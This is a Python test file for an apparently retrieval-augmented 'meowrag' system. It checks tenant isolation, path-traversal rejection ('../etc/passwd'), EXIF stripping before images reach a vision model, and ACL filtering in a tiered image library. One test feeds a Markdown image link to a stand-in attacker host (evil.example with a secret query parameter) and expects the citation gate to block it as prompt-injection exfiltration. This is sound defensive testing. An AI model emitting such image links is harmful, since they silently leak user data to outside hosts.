"""Phase D unit & integration tests: MediaAssetStore, Route-1 image ingestion, Hot/Cold TieredImageLibrary & Route-2 cross-modal."""

from __future__ import annotations

import io
import zipfile
from pathlib import Path

import pytest

from meowrag.domain.context import RequestContext, bind_request_context
from meowrag.domain.errors import PromptInjectionBlockedError
from meowrag.domain.models import Citation, ImageAssetRef, QueryRequest
from meowrag.domain.protocols import (
    GraphOrTreeRetrieverProtocol,
    MediaAssetStore,
    MultimodalEmbeddingProvider,
)
from meowrag.gateway.mock_provider import MockEmbeddingProvider
from meowrag.ingestion.image_ingestor import (
    TieredImageLibrary,
    extract_docx_images,
    ingest_document_images,
)
from meowrag.retrieval.citation_gate import VerbatimCitationGate
from meowrag.storage.blob.media_store import InMemoryMediaAssetStore, LocalFileMediaAssetStore
from meowrag.storage.memory_store import InMemoryKnowledgeStore
from meowrag.transports.container import ServiceContainer


def _make_jpeg_with_exif(secret: bytes = b"GPS_SECRET") -> bytes:
    payload = b"Exif\x00\x00" + secret
    app1 = b"\xff\xe1" + (len(payload) + 2).to_bytes(2, "big") + payload
    return b"\xff\xd8" + app1 + b"\xff\xda\x00\x02imgdata\xff\xd9"


@pytest.mark.unit
async def test_phase_d1_local_media_store_persistence_and_path_traversal_guard(tmp_path: Path) -> None:
    """D1/D2: LocalFileMediaAssetStore enforces tenant isolation, path-traversal safety, and persistence."""
    store = LocalFileMediaAssetStore(tmp_path / "media", public_base_url="https://cdn.local/assets")
    assert isinstance(store, MediaAssetStore)

    uri, url = await store.put_asset("tenant_a", "diag_01.png", b"\x89PNGdata", mime_type="image/png")
    assert uri == "media://file/tenant_a/diag_01.png"
    assert url == "https://cdn.local/assets/tenant_a/diag_01.png"

    loaded = await store.get_asset("tenant_a", "diag_01.png")
    assert loaded == (b"\x89PNGdata", "image/png")
    # Cross-tenant isolation
    assert await store.get_asset("tenant_b", "diag_01.png") is None

    # Path traversal rejected
    for bad in ("../etc/passwd", "a/b.png", ".."):
        with pytest.raises(ValueError, match="Unsafe"):
            await store.put_asset("tenant_a", bad, b"x")

    assert await store.delete_asset("tenant_a", "diag_01.png") is True
    assert await store.get_asset("tenant_a", "diag_01.png") is None


@pytest.mark.unit
async def test_phase_d2_route1_docx_image_extraction_exif_strip_and_safe_citation(tmp_path: Path) -> None:
    """D3 Route 1: Extract DOCX media -> preprocess -> strip EXIF -> MediaAssetStore -> VLM caption -> structured Citation."""
    jpeg_with_gps = _make_jpeg_with_exif(b"SECRET_OFFICE_COORDS")
    zbuf = io.BytesIO()
    with zipfile.ZipFile(zbuf, "w") as zf:
        zf.writestr("word/document.xml", b"<w:document/>")
        zf.writestr("word/media/wiring.jpg", jpeg_with_gps)

    extracted = extract_docx_images(zbuf.getvalue())
    assert len(extracted) == 1
    assert extracted[0].filename == "wiring.jpg"
    assert extracted[0].mime_type == "image/jpeg"

    preprocess_called = False

    async def _preprocess(raw: bytes, _name: str) -> bytes:
        nonlocal preprocess_called
        preprocess_called = True
        return raw

    async def _vlm_describer(raw: bytes, _name: str, _page: int | None) -> str:
        # EXIF MUST already be stripped BEFORE external VLM sees image bytes!
        assert b"SECRET_OFFICE_COORDS" not in raw
        return "接线原理图：DC24V 电源接端子 1-2，RS485 总线接端子 3-4。"

    media_store = LocalFileMediaAssetStore(tmp_path / "media", public_base_url="https://cdn.local/media")
    kb_store = InMemoryKnowledgeStore()
    emb = MockEmbeddingProvider()
    ctx = RequestContext(tenant_id="tenant_img", user_id="eng_1", acl_roles=frozenset({"public", "engineer"}))

    res = await ingest_document_images(
        ctx=ctx,
        doc_id="doc_wiring",
        title="接线手册图示",
        images=extracted,
        media_store=media_store,
        vlm_describer=_vlm_describer,
        doc_store=kb_store,
        vector_index=kb_store,
        embedding=emb,
        preprocess_hook=_preprocess,
        tier="hot_curated",
    )
    assert preprocess_called is True
    assert res.image_count == 1
    asset = res.assets[0]
    assert asset.image_url is not None and asset.image_url.startswith("https://cdn.local/media/tenant_img/")

    stored_img = await media_store.get_asset("tenant_img", asset.asset_id)
    assert stored_img is not None and b"SECRET_OFFICE_COORDS" not in stored_img[0]

    chunks = await kb_store.get_document_chunks(ctx, "doc_wiring")
    assert len(chunks) == 1
    assert chunks[0].metadata["images"][0]["asset_id"] == asset.asset_id

    # VerbatimCitationGate allows structured `Citation.image_assets`, while STILL blocking raw LLM Markdown exfiltration!
    gate = VerbatimCitationGate(allow_external_markdown_images=False)
    q_vec = (await emb.embed(["DC24V 接线"], role="query"))[0]
    hits = await kb_store.search_hybrid(ctx, "DC24V 接线", q_vec, top_k=3)
    pool = {hits[0].chunk.chunk_id: hits[0]}

    cit = Citation(
        doc_id="doc_wiring",
        chunk_id=hits[0].chunk.chunk_id,
        verbatim_quote="DC24V 电源接端子 1-2",
        image_assets=[ImageAssetRef.model_validate(chunks[0].metadata["images"][0])],
    )
    verified = gate.verify(answer="按接线图，DC24V 电源接端子 1-2。", citations=[cit], evidence_pool=pool)
    assert len(verified) == 1 and verified[0].image_assets[0].image_url == asset.image_url

    with pytest.raises(PromptInjectionBlockedError):
        gate.verify(
            answer="见图 ![leak](https://evil.example/x.png?secret=1)",
            citations=[cit],
            evidence_pool=pool,
        )


@pytest.mark.unit
async def test_phase_d3_tiered_image_library_hot_cold_and_route2_multimodal() -> None:
    """D3: Hot curated images serve at 0 live VLM calls; cold images lazily invoke VLM; Route-2 supports image-to-image."""

    class _MockCLIP:
        model_id = "mock-siglip-8d"
        dimension = 8

        async def embed_text(self, texts: list[str]) -> list[list[float]]:
            out: list[list[float]] = []
            for t in texts:
                if "拓扑" in t:
                    out.append([1.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0])
                else:
                    out.append([0.0, 1.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0])
            return out

        async def embed_image(self, images: list[bytes]) -> list[list[float]]:
            out: list[list[float]] = []
            for raw in images:
                if b"TOPOLOGY" in raw:
                    out.append([1.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0])
                else:
                    out.append([0.0, 1.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0])
            return out

    clip = _MockCLIP()
    assert isinstance(clip, MultimodalEmbeddingProvider)

    async def _lazy_vlm(raw: bytes, _name: str, _page: int | None) -> str:
        return "长尾实拍图：现场机柜配电空开跳闸状态指示。" if b"BREAKER" in raw else "其他图片"

    media = InMemoryMediaAssetStore(public_base_url="https://img.local")
    emb = MockEmbeddingProvider()
    lib = TieredImageLibrary(
        media_store=media,
        text_embedding=emb,
        multimodal_embedding=clip,
        live_vlm_describer=_lazy_vlm,
        hot_hit_threshold=0.5,
    )
    assert isinstance(lib, GraphOrTreeRetrieverProtocol)

    ctx_pub = RequestContext(tenant_id="t_img", user_id="u1", acl_roles=frozenset({"public"}))
    ctx_fin = RequestContext(tenant_id="t_img", user_id="fin1", acl_roles=frozenset({"public", "finance"}))

    await lib.register_hot_image(
        ctx_pub,
        doc_id="official_topo",
        title="官方网络拓扑步骤图",
        filename="topo.png",
        data=b"\x89PNG-TOPOLOGY-IMG",
        caption="官方网络拓扑步骤图：核心交换机连接网关与边缘节点。",
        acl_roles=frozenset({"public"}),
    )
    await lib.register_long_tail_image(
        ctx_pub,
        doc_id="field_breaker",
        title="现场配电空开实拍",
        filename="breaker.png",
        data=b"\x89PNG-BREAKER-IMG",
        caption="",  # Unannotated cold image -> lazy VLM only when hot tier misses!
        acl_roles=frozenset({"public"}),
    )
    await lib.register_hot_image(
        ctx_fin,
        doc_id="secret_pricing_chart",
        title="财务毛利图",
        filename="margin.png",
        data=b"\x89PNG-MARGIN",
        caption="机密财务毛利曲线：核心网关毛利率 62%。",
        acl_roles=frozenset({"finance"}),
    )

    # 1. Hot query hits pre-annotated official diagram with ZERO live VLM calls!
    hot_hits = await lib.retrieve(ctx_pub, "官方网络拓扑步骤图", top_k=3)
    assert len(hot_hits) >= 1
    assert hot_hits[0].chunk.doc_id == "official_topo"
    assert lib.live_vlm_calls == 0

    # 2. Cold query misses hot threshold -> lazily invokes VLM on long-tail image, never leaks finance image
    lib._hot_hit_threshold = 0.99  # Force escalation to cold tier for test
    cold_hits = await lib.retrieve(ctx_pub, "配电空开跳闸状态", top_k=5)
    assert lib.live_vlm_calls == 1
    assert any(h.chunk.doc_id == "field_breaker" for h in cold_hits)
    assert all(h.chunk.doc_id != "secret_pricing_chart" for h in cold_hits)

    # 3. Route-2 image-to-image search via MultimodalEmbeddingProvider
    img_hits = await lib.search_by_image(ctx_pub, b"\x89PNG-TOPOLOGY-QUERY", top_k=2)
    assert len(img_hits) >= 1 and img_hits[0].chunk.doc_id == "official_topo"

    # 4. Wired seamlessly as federated retriever in ServiceContainer
    lib._hot_hit_threshold = 0.5
    container = await ServiceContainer.create_local_offline(initial_documents=[])
    container.plugins.federated_retrievers = [lib]
    with bind_request_context(ctx_pub):
        ans = await container.harness.run(QueryRequest(question="官方网络拓扑步骤图"))
    assert ans.refused is False
    assert any(c.doc_id == "official_topo" for c in ans.citations)
